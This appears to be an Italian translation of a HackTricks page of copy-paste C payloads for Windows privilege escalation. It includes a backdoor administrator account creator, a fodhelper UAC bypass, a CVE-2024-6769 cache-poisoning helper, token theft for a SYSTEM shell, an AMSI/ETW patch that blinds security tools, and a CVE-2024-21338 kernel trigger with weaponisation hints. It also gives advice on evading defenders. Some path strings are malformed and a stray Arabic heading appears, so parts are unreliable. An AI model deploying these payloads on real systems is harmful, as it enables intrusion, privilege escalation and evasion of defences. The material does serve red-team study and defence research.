# <span class="translation-source-anchor" id="windows-c-payloads"></span>Payload C per Windows

{{#include ../../banners/hacktricks-training.md}}

Questa pagina raccoglie **piccoli frammenti di codice C autonomi** , utili durante l'escalation dei privilegi locali in Windows o nelle attività post-exploitation.  Ogni payload è progettato per essere **facile da copiare e incollare**, richiede solo le API di Windows e il runtime C e può essere compilato con `i686-w64-mingw32-gcc` (x86) o `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Questi payload presuppongono che il processo disponga già dei privilegi minimi necessari per eseguire l'azione (ad es. `SeDebugPrivilege`, `SeImpersonatePrivilege` o un contesto a integrità media per aggirare UAC).  Sono destinati a **contesti red team o CTF** in cui lo sfruttamento di una vulnerabilità ha consentito l'esecuzione di codice nativo arbitrario.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Aggiungere un utente amministratore locale

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Aggiramento UAC – Hijack del Registro di `fodhelper.exe` (integrità media → alta)
Quando viene eseguito il binario attendibile **`fodhelper.exe`** , interroga il percorso del Registro qui sotto **senza filtrare il verbo `DelegateExecute`**.  Inserendo il nostro comando in quella chiave, un utente malintenzionato può aggirare UAC *senza* scrivere file su disco.<sup>[[1]](#references)</sup>

*Percorso del Registro interrogato da `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Una PoC minimale che apre un `cmd.exe` con privilegi elevati:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Testato su Windows 10 22H2 e Windows 11 23H2 (patch di luglio 2025). L'aggiramento funziona ancora perché Microsoft non ha corretto il controllo di integrità mancante nel percorso `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Aggiramento UAC – Avvelenamento della cache del contesto di attivazione (`ctfmon.exe`, CVE-2024-6769)
La rimappatura dell'unità e l'avvelenamento della cache del contesto di attivazione funzionano ancora sulle versioni aggiornate di Windows 10/11, perché `ctfmon.exe` viene eseguito come processo dell'interfaccia utente attendibile a integrità elevata, che carica senza problemi dall'unità `C:` impersonata dal chiamante e riutilizza qualsiasi reindirizzamento DLL memorizzato nella cache da `CSRSS`. L'abuso procede così: reindirizzare `C:` a un'unità controllata dall'utente malintenzionato, inserire un `msctf.dll` trojanizzato, avviare `ctfmon.exe` per ottenere l'integrità elevata, quindi chiedere a `CSRSS` di memorizzare nella cache un manifest che reindirizzi una DLL usata da un binario con elevazione automatica (ad es. `fodhelper.exe`), così al successivo avvio verrà caricato il tuo payload senza una richiesta UAC.<sup>[[5]](#references)</sup>

سير عمل عملي:
1. Prepara una struttura `%SystemRoot%\System32` fittizia e copia il binario legittimo che intendi dirottare (spesso `ctfmon.exe`).
2. Usa `DefineDosDevice(DDD_RAW_TARGET_PATH)` per rimappare `C:` nel tuo processo, mantenendo `DDD_NO_BROADCAST_SYSTEM` affinché la modifica rimanga locale.
3. Inserisci la DLL e il manifest nella struttura fittizia, chiama `CreateActCtx/ActivateActCtx` per inserire il manifest nella cache del contesto di attivazione, quindi avvia il binario con elevazione automatica affinché risolva la DLL reindirizzata direttamente nel tuo shellcode.
4. Al termine, elimina la voce dalla cache (`sxstrace ClearCache`) o riavvia per cancellare le tracce dell'utente malintenzionato.

<details>
<summary>C - Helper per avvelenare il manifest e simulare un'unità (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Suggerimento per la pulizia: dopo aver ottenuto SYSTEM, durante i test esegui `sxstrace Trace -logfile %TEMP%\sxstrace.etl` seguito da `sxstrace Parse`. Se nel log compare il nome del tuo manifest, possono vederlo anche i difensori, quindi cambia i percorsi a ogni esecuzione.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Avviare una shell SYSTEM tramite duplicazione del token (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Se il processo corrente dispone di **entrambi** i privilegi `SeDebug` e `SeImpersonate` (situazione comune per molti account di servizio), puoi sottrarre il token da `winlogon.exe`, duplicarlo e avviare un processo con privilegi elevati:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Per una spiegazione più approfondita del funzionamento, vedi:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Patch AMSI ed ETW in memoria (elusione delle difese)
La maggior parte dei moderni motori AV/EDR si affida a **AMSI** e **ETW** per analizzare i comportamenti malevoli. Applicare patch a entrambe le interfacce all'inizio, all'interno del processo corrente, impedisce la scansione dei payload basati su script (ad es. PowerShell, JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*La patch precedente interessa solo il processo corrente; avviando un nuovo processo PowerShell dopo averla applicata, questo verrà eseguito senza controlli AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Creare un processo figlio come Protected Process Light (PPL)
Richiedi un livello di protezione PPL per un processo figlio al momento della creazione usando `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Questa è un'API documentata e l'operazione riuscirà solo se l'immagine di destinazione è firmata per la classe di firmatario richiesta (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Livelli più comunemente utilizzati:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Verifica il risultato con Process Explorer/Process Hacker controllando la colonna Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Da Local Service al kernel tramite Smart-Hash di `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` espone un oggetto dispositivo (`\\.\\AppID`) il cui IOCTL di manutenzione dello smart-hash accetta puntatori a funzione forniti dall'utente ogni volta che il chiamante viene eseguito come `LOCAL SERVICE`; Lazarus sta sfruttando questa possibilità per disabilitare PPL e caricare driver arbitrari, quindi i red team dovrebbero avere un trigger già pronto per l'uso in laboratorio.<sup>[[6]](#references)</sup>

Note operative:
- Serve comunque un token `LOCAL SERVICE`. Sottrailo da `Schedule` o `WdiServiceHost` usando `SeImpersonatePrivilege`, quindi impersona l'account prima di accedere al dispositivo, così i controlli ACL vengono superati.
- L'IOCTL `0x22A018` si aspetta una struct contenente due puntatori a callback (lunghezza della query + funzione di lettura). Punta entrambi a stub in modalità utente che creino una sovrascrittura del token o mappino primitive ring-0, ma mantieni i buffer RWX per evitare che KernelPatchGuard provochi un arresto anomalo a metà della catena.
- Al termine, interrompi l'impersonificazione e ripristina l'handle del dispositivo; ora i difensori cercano handle `Device\\AppID` insoliti, quindi chiudilo immediatamente una volta ottenuti i privilegi.

<details>
<summary>C - Scheletro di trigger per lo sfruttamento dello smart-hash di `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Correzione minima per una versione armata: mappa una sezione RWX con `VirtualAlloc`, copia al suo interno lo stub per la duplicazione del token, imposta `KernelThunk = section` e, quando `DeviceIoControl` restituisce il controllo, dovresti avere privilegi SYSTEM anche sotto PPL.

---

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Primo articolo: Benvenuto e bypass UAC fileless (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Bypass AMSI tramite patch della memoria](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – avvio minimale di processi PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Funzione UpdateProcThreadAttribute (app Win32) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Una nuova catena di exploit consente di bypassare l'UAC di Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus e il rootkit FudModule: oltre il BYOVD, con una vulnerabilità zero-day da amministratore a kernel](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
